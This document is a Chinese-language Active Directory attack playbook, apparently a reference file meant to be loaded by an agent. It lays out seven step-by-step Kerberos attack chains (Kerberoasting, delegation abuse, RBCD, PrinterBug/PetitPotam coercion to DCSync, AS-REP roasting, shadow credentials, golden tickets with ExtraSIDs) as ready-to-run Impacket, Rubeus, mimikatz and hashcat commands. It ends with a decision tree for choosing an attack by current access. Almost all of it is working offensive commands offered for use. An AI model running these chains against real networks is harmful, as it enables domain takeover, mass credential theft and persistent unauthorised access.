# Kerberos 多步攻击链

> **加载判据**：当需要组合多种 AD 技术的端到端 Kerberos 攻击链时加载本文。
## 1. 链：KERBEROAST → 约束委派 → 域管理员

### 场景
低权限域用户 → 破解服务账户 → 滥用委派 → DA。

```
第 1 步：Kerberoast
│  GetUserSPNs.py DOMAIN/lowpriv:password -dc-ip DC -request
│  hashcat -m 13100 tgs.txt wordlist.txt
│  → 已破解：svc_backup / P@ssw0rd2024
│
第 2 步：枚举委派
│  findDelegation.py DOMAIN/svc_backup:P@ssw0rd2024 -dc-ip DC
│  → svc_backup 对 cifs/DC01.domain.com 拥有约束委派
│
第 3 步：S4U2Self + S4U2Proxy
│  getST.py -spn cifs/DC01.domain.com -impersonate administrator DOMAIN/svc_backup:P@ssw0rd2024
│
第 4 步：以 administrator 身份访问 DC
│  export KRB5CCNAME=administrator.ccache
│  secretsdump.py -k -no-pass DC01.domain.com
│  → 域哈希已导出
```## 2. 链：RBCD + KERBEROS → 横向移动

### 场景
对某台计算机的 `msDS-AllowedToActOnBehalfOfOtherIdentity` 拥有写权限 → RBCD → 横向移动到该主机。

```
第 1 步：定位可写的计算机对象
│  （通过 BloodHound：对 TARGET$ 拥有 GenericWrite）
│
第 2 步：创建机器账户
│  addcomputer.py -computer-name 'EVIL$' -computer-pass 'Passw0rd!' DOMAIN/user:pass -dc-ip DC
│
第 3 步：设置 RBCD
│  rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write DOMAIN/user:pass -dc-ip DC
│
第 4 步：S4U 链
│  getST.py -spn cifs/TARGET.domain.com -impersonate administrator DOMAIN/'EVIL$':'Passw0rd!' -dc-ip DC
│
第 5 步：使用票据
│  export KRB5CCNAME=administrator.ccache
│  psexec.py -k -no-pass TARGET.domain.com
```## 3. 链：非约束委派 + PRINTERBUG → DCSYNC

### 场景
已攻陷的主机具备非约束委派 → 诱骗 DC 认证 → 捕获 DC 的 TGT → DCSync。

```
第 1 步：确认非约束委派
│  Get-DomainComputer -Unconstrained（通过 PowerView）
│  → WEBSRV01.domain.com 具备非约束委派
│
第 2 步：在 WEBSRV01 上启动 Rubeus 监听
│  Rubeus.exe monitor /interval:5 /nowrap /targetuser:DC01$
│
第 3 步：诱骗 DC 认证
│  # 从任意域内机器触发 PrinterBug：
│  SpoolSample.exe DC01.domain.com WEBSRV01.domain.com
│  # 或使用 PetitPotam：
│  PetitPotam.py WEBSRV01.domain.com DC01.domain.com
│
第 4 步：从 Rubeus 输出中捕获 DC01$ 的 TGT
│  Rubeus.exe ptt /ticket:base64_DC01_TGT
│
第 5 步：用 DC 机器票据执行 DCSync
│  mimikatz # lsadump::dcsync /domain:domain.com /user:krbtgt
│  → 取得 krbtgt 哈希 → 具备黄金票据能力
```## 4. 链：AS-REP ROAST → ACL 滥用 → DCSYNC

### 场景
初始无凭据 → AS-REP roast → 破解出的用户经 ACL 路径拥有 DCSync 权限。

```
第 1 步：枚举未启用预认证的用户（无需凭据）
│  GetNPUsers.py DOMAIN/ -usersfile users.txt -dc-ip DC -format hashcat
│  → $krb5asrep$23$svc_monitor@DOMAIN:...
│
第 2 步：破解 AS-REP 哈希
│  hashcat -m 18200 asrep.txt wordlist.txt
│  → svc_monitor / Welcome2024!
│
第 3 步：BloodHound 枚举
│  bloodhound-python -d domain.com -u svc_monitor -p Welcome2024! -c all -dc DC01
│  → svc_monitor 对 IT-ADMINS 组拥有 GenericAll
│  → IT-ADMINS 组拥有 DCSync 权限
│
第 4 步：将自身加入 IT-ADMINS
│  net rpc group addmem "IT-ADMINS" svc_monitor -U DOMAIN/svc_monitor -S DC01
│
第 5 步：DCSync
│  secretsdump.py DOMAIN/svc_monitor:Welcome2024!@DC01
│  → 全部域哈希
```## 5. 链：通过 ACL 的定向 KERBEROAST

### 场景
对某用户拥有 GenericWrite → 设置 SPN → kerberoast → 破解密码。

```
第 1 步：定位 GenericWrite 权限
│  BloodHound：用户 "lowpriv" 对 "svc_admin" 拥有 GenericWrite
│
第 2 步：为目标用户设置 SPN（定向 kerberoasting）
│  # PowerView
│  Set-DomainObject -Identity svc_admin -Set @{serviceprincipalname='fake/service'}
│  # 或 Impacket
│  addspn.py -u DOMAIN/lowpriv -p password -t svc_admin -s fake/service DC01
│
第 3 步：对目标执行 Kerberoast
│  GetUserSPNs.py DOMAIN/lowpriv:password -dc-ip DC01 -request-user svc_admin
│
第 4 步：破解并清理
│  hashcat -m 13100 tgs.txt wordlist.txt
│  # 移除伪造的 SPN
│  Set-DomainObject -Identity svc_admin -Clear serviceprincipalname
```## 6. 链：黄金票据 → 跨域提权

### 场景
子域已攻陷 → 带 SID 历史的黄金票据 → 父域的企业管理员。

```
第 1 步：获取子域的 krbtgt 哈希
│  secretsdump.py CHILD/administrator@childDC -just-dc-user krbtgt
│
第 2 步：获取父域 SID 与 Enterprise Admins 组的 RID
│  lookupsid.py PARENT/user:pass@parentDC 0
│  → 父域 SID：S-1-5-21-PARENT...
│  → Enterprise Admins RID：519
│
第 3 步：伪造带 SID 历史（ExtraSIDs）的黄金票据
│  ticketer.py -nthash KRBTGT_HASH \
│    -domain-sid S-1-5-21-CHILD... \
│    -domain CHILD.PARENT.COM \
│    -extra-sid S-1-5-21-PARENT...-519 \
│    administrator
│
第 4 步：访问父域 DC
│  export KRB5CCNAME=administrator.ccache
│  psexec.py -k -no-pass PARENT.COM/administrator@parentDC.parent.com
```## 7. 链：影子凭据 + KERBEROS

### 场景
对用户拥有 GenericWrite → 影子凭据 → 基于证书的认证 → TGT。

```
第 1 步：定位对目标用户/计算机的 GenericWrite
│  BloodHound 路径分析
│
第 2 步：添加影子凭据（msDS-KeyCredentialLink）
│  # Whisker（Windows）
│  Whisker.exe add /target:svc_admin /domain:domain.com /dc:DC01
│  → 已生成证书与设备 ID
│
│  # pyWhisker（Linux）
│  pywhisker.py -d domain.com -u lowpriv -p password --target svc_admin --action add --dc-ip DC01
│
第 3 步：用证书获取 TGT（PKINIT）
│  Rubeus.exe asktgt /user:svc_admin /certificate:cert.pfx /password:certpass /ptt
│
│  # 或使用 PKINITtools
│  gettgtpkinit.py -cert-pfx cert.pfx -pfx-pass certpass DOMAIN/svc_admin tgt.ccache
│
第 4 步：用 TGT 发起后续攻击
│  export KRB5CCNAME=tgt.ccache
│  # 此时以 svc_admin 身份行动
```## 8. 攻击链选择指南

```
你拥有什么访问权限？
│
├── 无域凭据
│   ├── 有用户名列表？ → AS-REP Roast（链 4）
│   └── 仅有网络访问？ → NTLM 中继 → 参见 ntlm-relay-coercion
│
├── 低权限域用户
│   ├── 发现可 Kerberoast 的 SPN？ → Kerberoast 链（链 1）
│   ├── 对用户拥有 GenericWrite？ → 定向 Kerberoast（链 5）或影子凭据（链 7）
│   ├── 对计算机拥有 GenericWrite？ → RBCD（链 2）
│   └── 存在非约束委派主机？ → PrinterBug 链（链 3）
│
├── 服务账户已攻陷
│   ├── 具备约束委派？ → S4U 链（链 1）
│   └── 无委派？ → 针对特定服务的白银票据
│
├── 子域中的域管理员
│   └── 想要父域？ → 黄金票据 + ExtraSIDs（链 6）
│
└── 拥有 krbtgt 哈希
    ├── 黄金票据（基础持久化）
    ├── 钻石票据（规避型持久化）
    └── 蓝宝石票据（最难检测）
```
